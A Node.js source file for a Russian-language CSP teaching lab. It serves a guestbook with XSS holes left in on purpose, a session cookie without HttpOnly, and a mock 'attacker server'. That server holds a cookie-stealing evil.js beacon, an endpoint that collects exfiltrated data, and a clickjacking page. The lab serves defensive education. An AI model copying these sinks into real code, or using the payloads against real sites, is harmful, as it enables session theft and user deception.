'use strict';
/**
 * Content Security Policy — интерактивная учебная лаборатория.
 * Один процесс поднимает два сервиса:
 *   :3100 — Dashboard (policy builder, консоль атак, монитор нарушений, «сервер атакующего»)
 *   :4100 — Target App (уязвимая «гостевая книга» с XSS-точками, CSP применяется к ней)
 *
 * Запуск: node server.js  →  открыть http://localhost:3100
 * Внешних зависимостей нет — только стандартная библиотека Node.js.
 */
const http = require('node:http');
const crypto = require('node:crypto');
const fs = require('node:fs');
const path = require('node:path');

const DASH = 'http://localhost:3100';
const TARGET = 'http://localhost:4100';

// ---------------------------------------------------------------------------
// Состояние
// ---------------------------------------------------------------------------
// Активная политика target-приложения: профиль из PROFILES или custom-строка.
const policy = { profile: 'none', mode: 'enforce', custom: '' };

const messages = [
  { text: 'Привет! Это легитимное сообщение гостевой книги.', ts: Date.now(), safe: true },
];
const reports = []; // CSP-отчёты от браузеров
const loot = [];    // данные, украденные «атакующим»

// ---------------------------------------------------------------------------
// Профили политик. {nonce} подставляется при каждом ответе.
// Обрати внимание: form-action, base-uri и frame-ancestors НЕ наследуются
// от default-src — поэтому "basic" профиль оставляет clickjacking и
// подмену формы открытыми. Это специально: классическая ошибка конфигурации.
// ---------------------------------------------------------------------------
function buildPolicy(nonce) {
  let p;
  switch (policy.profile) {
    case 'weak':
      p = `default-src * 'unsafe-inline' 'unsafe-eval' data: blob:`;
      break;
    case 'basic':
      p = `default-src 'self'`;
      break;
    case 'strict':
      p = `default-src 'none'; script-src 'self' 'nonce-${nonce}'; style-src 'self' 'unsafe-inline'; ` +
          `img-src 'self'; connect-src 'self'; form-action 'self'; base-uri 'none'; frame-ancestors 'none'`;
      break;
    case 'custom':
      p = (policy.custom || '').replaceAll('{nonce}', `'nonce-${nonce}'`);
      if (!p.trim()) return null;
      break;
    default:
      return null; // none — заголовок не ставится
  }
  return `${p}; report-uri ${DASH}/api/csp-report`;
}

const PROFILE_NAMES = {
  none: 'Без CSP',
  weak: `Слабая: default-src * 'unsafe-inline' 'unsafe-eval'`,
  basic: `Базовая: default-src 'self'`,
  strict: `Строгая + nonce (default-src 'none', явные директивы)`,
  custom: 'Своя политика (builder)',
};

// ---------------------------------------------------------------------------
// Шина событий (SSE) для дашборда
// ---------------------------------------------------------------------------
const sseClients = new Set();
function push(item) {
  const line = `data: ${JSON.stringify(item)}\n\n`;
  for (const res of sseClients) {
    try { res.write(line); } catch { sseClients.delete(res); }
  }
}
let eventId = 0;
const events = [];
function pushEvent(from, to, title, detail = '', type = 'http') {
  const ev = { kind: 'event', id: ++eventId, ts: Date.now(), from, to, title, detail, type };
  events.push(ev);
  if (events.length > 300) events.splice(0, events.length - 300);
  push(ev);
}
function pushReport(report) {
  const item = { kind: 'violation', ts: Date.now(), report };
  reports.push(item);
  if (reports.length > 200) reports.splice(0, reports.length - 200);
  push(item);
}
function pushLoot(entry) {
  loot.push(entry);
  if (loot.length > 200) loot.splice(0, loot.length - 200);
  push({ kind: 'loot', ts: Date.now(), entry });
}

// ---------------------------------------------------------------------------
// HTTP-хелперы
// ---------------------------------------------------------------------------
function send(res, status, body, contentType = 'text/plain; charset=utf-8', extra = {}) {
  res.writeHead(status, { 'Content-Type': contentType, ...extra });
  res.end(body);
}
const json = (res, status, obj) => send(res, status, JSON.stringify(obj, null, 2), 'application/json; charset=utf-8');
const readBody = (req) => new Promise((resolve) => {
  let data = '';
  req.on('data', (c) => { data += c; if (data.length > 1e6) req.destroy(); });
  req.on('end', () => resolve(data));
});
const esc = (s) => String(s).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));

// ===========================================================================
// TARGET APP (порт 4100) — уязвимая гостевая книга.
// Умышленные XSS-точки: сообщения и параметр ?q вставляются в HTML без
// экранирования. CSP — единственная линия защиты, ею и управляем.
// ===========================================================================
const TARGET_APP_JS = `'use strict';
// Легитимный внешний скрипт target-приложения (same origin).
document.addEventListener('DOMContentLoaded', () => {
  const btn = document.getElementById('calcBtn');
  if (btn) btn.addEventListener('click', () => {
    const out = document.getElementById('calcOut');
    try {
      out.textContent = '= ' + eval(document.getElementById('calcInput').value);
    } catch (e) {
      out.textContent = 'eval заблокирован CSP: ' + e.message;
    }
  });
});
`;

const TARGET_LOGO = `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><rect width="64" height="64" rx="12" fill="#1f6feb"/><text x="32" y="42" font-size="28" text-anchor="middle" fill="#fff" font-family="sans-serif">T</text></svg>`;

function pageTarget(nonce, q, pol, mode) {
  const msgs = messages.map((m) =>
    // УЯЗВИМОСТЬ: m.text вставляется без экранирования (stored XSS sink)
    `<div class="msg">${m.text}</div>`).join('\n');
  return `<!doctype html><html lang="ru"><head><meta charset="utf-8"><title>Target App — гостевая книга</title>
<style>
body{font-family:-apple-system,Segoe UI,Roboto,sans-serif;background:#f6f8fa;color:#1f2328;max-width:720px;margin:40px auto;padding:0 20px}
.card{background:#fff;border:1px solid #d0d7de;border-radius:10px;padding:20px;margin-bottom:16px}
input,button{padding:8px 12px;border-radius:6px;border:1px solid #d0d7de;font-size:14px}
button{background:#1f6feb;color:#fff;border:0;cursor:pointer}
.msg{background:#f6f8fa;border:1px solid #d0d7de;border-radius:8px;padding:10px;margin:8px 0;word-break:break-word}
.badge{display:inline-block;border-radius:12px;padding:2px 10px;font-size:12px;background:#ddf4e4;color:#1a7f37;border:1px solid #1a7f37}
.badge.off{background:#ffebe9;color:#cf222e;border-color:#cf222e}
small{color:#57606a} code{background:#eff1f3;padding:1px 5px;border-radius:4px}
</style></head><body>
<div class="card">
  <h1>Гостевая книга <img src="/static/logo.svg" width="28" style="vertical-align:middle"></h1>
  <small>Target App :4100 · CSP:
    <span class="badge ${pol ? '' : 'off'}">${pol ? esc(PROFILE_NAMES[policy.profile]) + (mode === 'report-only' ? ' (Report-Only)' : '') : 'ОТКЛЮЧЕНА'}</span>
  </small>
  ${q ? `<p>Результаты поиска по запросу: <b>${q}</b></p>` : ''}
</div>
<div class="card">
  <form method="POST" action="/messages">
    <input name="text" style="width:70%" placeholder="Оставьте сообщение…">
    <button>Отправить</button>
  </form>
  <div id="messages">${msgs}</div>
</div>
<div class="card">
  <h3>Легитимный inline-скрипт (nonce)</h3>
  <small>Текущее время появляется только если script-src разрешил этот блок через nonce:</small>
  <div id="clock" class="msg">⛔ inline-скрипт не выполнился (заблокирован CSP?)</div>
  <h3>Калькулятор на eval()</h3>
  <input id="calcInput" value="2+2*3"> <button id="calcBtn" type="button">Вычислить (eval)</button>
  <div id="calcOut" class="msg"></div>
</div>
<script nonce="${nonce}">
  document.getElementById('clock').textContent = '✅ inline-скрипт с nonce выполнился: ' + new Date().toLocaleTimeString();
  if (new URLSearchParams(location.search).get('evalDemo')) {
    const out = document.getElementById('calcOut');
    try { out.textContent = 'eval("2+2*3") = ' + eval('2+2*3'); }
    catch (e) { out.textContent = 'eval заблокирован CSP: ' + e.message; }
  }
</script>
<script src="/static/app.js"></script>
</body></html>`;
}

async function targetHandler(req, res) {
  const url = new URL(req.url, TARGET);
  const nonce = crypto.randomBytes(12).toString('base64');
  const pol = buildPolicy(nonce);
  const cspHeaders = {
    'Set-Cookie': 'session=alice-demo-cookie-7f3a; SameSite=Lax; Path=/', // намеренно без HttpOnly — для демо кражи
  };
  if (pol) {
    cspHeaders[policy.mode === 'report-only'
      ? 'Content-Security-Policy-Report-Only'
      : 'Content-Security-Policy'] = pol;
  }

  if (url.pathname === '/static/app.js') return send(res, 200, TARGET_APP_JS, 'text/javascript; charset=utf-8', cspHeaders);
  if (url.pathname === '/static/logo.svg') return send(res, 200, TARGET_LOGO, 'image/svg+xml', cspHeaders);

  if (url.pathname === '/messages' && req.method === 'POST') {
    const body = Object.fromEntries(new URLSearchParams(await readBody(req)));
    const text = String(body.text || '').slice(0, 2000);
    messages.push({ text, ts: Date.now() });
    const isAttack = /<\s*(script|img|form|base|iframe|svg)/i.test(text);
    pushEvent(isAttack ? 'attacker' : 'browser', 'target',
      isAttack ? 'Stored XSS: payload сохранён в гостевой книге' : 'POST /messages (легитимное сообщение)',
      text, isAttack ? 'attack' : 'http');
    send(res, 303, '', 'text/plain', { Location: '/' });
    return;
  }

  if (url.pathname === '/') {
    const q = url.searchParams.get('q'); // УЯЗВИМОСТЬ: reflected XSS sink
    if (q && /<\s*(script|img|form|base|iframe|svg)/i.test(q)) {
      pushEvent('attacker', 'browser', 'Reflected XSS: жертва открыла ссылку с payload', q, 'attack');
    }
    return send(res, 200, pageTarget(nonce, q, pol, policy.mode), 'text/html; charset=utf-8', cspHeaders);
  }

  return send(res, 404, 'not found');
}

// ===========================================================================
// DASHBOARD (порт 3100): статика + API + «сервер атакующего»
// ===========================================================================
const MIME = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8' };

// JS, который отдаётся «внешнему скрипту атакующего» для демо №3
const EVIL_JS = `new Image().src = '${DASH}/attacker/collect?d=' + encodeURIComponent('evil.js украл cookie: ' + document.cookie);
document.title = 'PWNED by evil.js';
`;

const CLICKJACK_PAGE = `<!doctype html><html lang="ru"><head><meta charset="utf-8"><title>Розыгрыш призов!</title>
<style>
body{font-family:sans-serif;background:#2b1a3d;color:#f0e6ff;max-width:860px;margin:30px auto;padding:0 20px}
.wrap{position:relative}
iframe{width:820px;height:560px;border:2px dashed #f85149;opacity:0.55}
.trap{position:absolute;left:190px;top:96px;z-index:2;background:#ffb224;color:#3d2b00;border:0;padding:12px 22px;border-radius:8px;font-size:16px;font-weight:700;cursor:pointer}
code{background:#1a0f26;padding:1px 6px;border-radius:4px}
</style></head><body>
<h1>🎁 Супер-розыгрыш! Нажми кнопку и получи приз</h1>
<p>Кнопка «Получить приз» стоит ровно над кнопкой «Отправить» гостевой книги (iframe приглушён).
Клик жертвы отправит сообщение от её имени. Если внизу пусто и в консоли ошибка — сработал <code>frame-ancestors</code>.</p>
<div class="wrap">
  <button class="trap">Получить приз 🎁</button>
  <iframe src="${TARGET}/"></iframe>
</div>
</body></html>`;

async function dashHandler(req, res) {
  const url = new URL(req.url, DASH);
  const p = url.pathname;

  // --- SSE ---
  if (p === '/api/events') {
    res.writeHead(200, { 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-cache', Connection: 'keep-alive' });
    res.write(`data: ${JSON.stringify({ kind: 'history', events, reports, loot })}\n\n`);
    sseClients.add(res);
    req.on('close', () => sseClients.delete(res));
    return;
  }

  // --- состояние / управление политикой ---
  if (p === '/api/state') {
    return json(res, 200, {
      ...policy,
      profiles: PROFILE_NAMES,
      example: buildPolicy('EXAMPLE_NONCE'),
      origins: { dashboard: DASH, target: TARGET },
    });
  }
  if (p === '/api/profile' && req.method === 'POST') {
    const body = JSON.parse((await readBody(req)) || '{}');
    if (body.profile) policy.profile = body.profile;
    if (body.mode) policy.mode = body.mode;
    if (typeof body.custom === 'string') { policy.custom = body.custom; policy.profile = 'custom'; }
    pushEvent('dashboard', 'target', 'Политика изменена',
      `профиль: ${PROFILE_NAMES[policy.profile]}\nрежим: ${policy.mode}\n${buildPolicy('{nonce}') || '(CSP отключена)'}`);
    return json(res, 200, { ok: true, ...policy, example: buildPolicy('EXAMPLE_NONCE') });
  }

  // --- инъекция stored payload (от имени атакующего) ---
  if (p === '/api/inject' && req.method === 'POST') {
    const body = JSON.parse((await readBody(req)) || '{}');
    const text = String(body.text || '').slice(0, 2000);
    messages.push({ text, ts: Date.now() });
    pushEvent('attacker', 'target', 'Stored XSS: payload сохранён в гостевой книге', text, 'attack');
    return json(res, 200, { ok: true, open: `${TARGET}/` });
  }

  // --- приёмник CSP-отчётов от браузеров (report-uri) ---
  if (p === '/api/csp-report' && req.method === 'POST') {
    const raw = await readBody(req);
    let report = {};
    try { report = JSON.parse(raw)['csp-report'] || {}; } catch { report = { _raw: raw }; }
    pushReport(report);
    pushEvent('browser', 'dashboard', `CSP violation: ${report['violated-directive'] || '?'}`,
      `blocked: ${report['blocked-uri'] || '(inline)'}\nsource: ${report['source-file'] || '—'}:${report['line-number'] ?? ''}`, 'attack');
    res.writeHead(204);
    return res.end();
  }

  if (p === '/api/loot') return json(res, 200, loot);
  if (p === '/api/reports') return json(res, 200, reports);
  if (p === '/api/reset' && req.method === 'POST') {
    events.length = 0; reports.length = 0; loot.length = 0;
    messages.length = 0;
    messages.push({ text: 'Привет! Это легитимное сообщение гостевой книги.', ts: Date.now(), safe: true });
    pushEvent('dashboard', 'dashboard', 'Состояние сброшено', 'Сообщения, отчёты и перехваченное очищены');
    return json(res, 200, { ok: true });
  }

  // --- «сервер атакующего» ---
  if (p === '/attacker/collect') {
    let data = Object.fromEntries(url.searchParams);
    if (req.method === 'POST') data = { ...data, ...Object.fromEntries(new URLSearchParams(await readBody(req))) };
    pushLoot({ ts: new Date().toISOString(), via: req.method === 'POST' ? 'form/img POST' : 'img/fetch beacon', data });
    pushEvent('browser', 'attacker', 'ЭКСФИЛЬТРАЦИЯ: данные улетели атакующему', JSON.stringify(data), 'attack');
    if (req.method === 'POST') {
      return send(res, 200, '<h1 style="font-family:sans-serif">Данные формы украдены 🎣</h1>', 'text/html; charset=utf-8');
    }
    // 1x1 gif — чтобы <img> не выглядел сломанным
    const gif = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');
    res.writeHead(200, { 'Content-Type': 'image/gif' });
    return res.end(gif);
  }
  if (p === '/attacker/evil.js') return send(res, 200, EVIL_JS, 'text/javascript; charset=utf-8');
  if (p === '/attacker/frame.html') return send(res, 200, CLICKJACK_PAGE, 'text/html; charset=utf-8');

  // --- статика ---
  const file = p === '/' ? 'index.html' : p.slice(1);
  const fp = path.normalize(path.join(__dirname, 'public', file));
  if (!fp.startsWith(path.join(__dirname, 'public'))) return send(res, 403, 'forbidden');
  fs.readFile(fp, (err, content) => {
    if (err) return send(res, 404, 'not found');
    send(res, 200, content, MIME[path.extname(fp)] || 'application/octet-stream');
  });
}

// ===========================================================================
// Запуск
// ===========================================================================
function listen(name, port, handler) {
  const srv = http.createServer((req, res) => {
    handler(req, res).catch((e) => {
      console.error(`[${name}]`, e);
      if (!res.headersSent) json(res, 500, { error: 'internal', detail: String(e) });
      else res.end();
    });
  });
  srv.on('error', (e) => {
    if (e.code === 'EADDRINUSE') {
      console.error(`✖ Порт ${port} занят (${name}). lsof -i :${port}`);
      process.exit(1);
    }
    throw e;
  });
  srv.listen(port, () => console.log(`✔ ${name.padEnd(26)} http://localhost:${port}`));
}

listen('Dashboard (панель CSP)', 3100, dashHandler);
listen('Target App (гостевая книга)', 4100, targetHandler);
console.log('\nОткройте в браузере: http://localhost:3100\n');
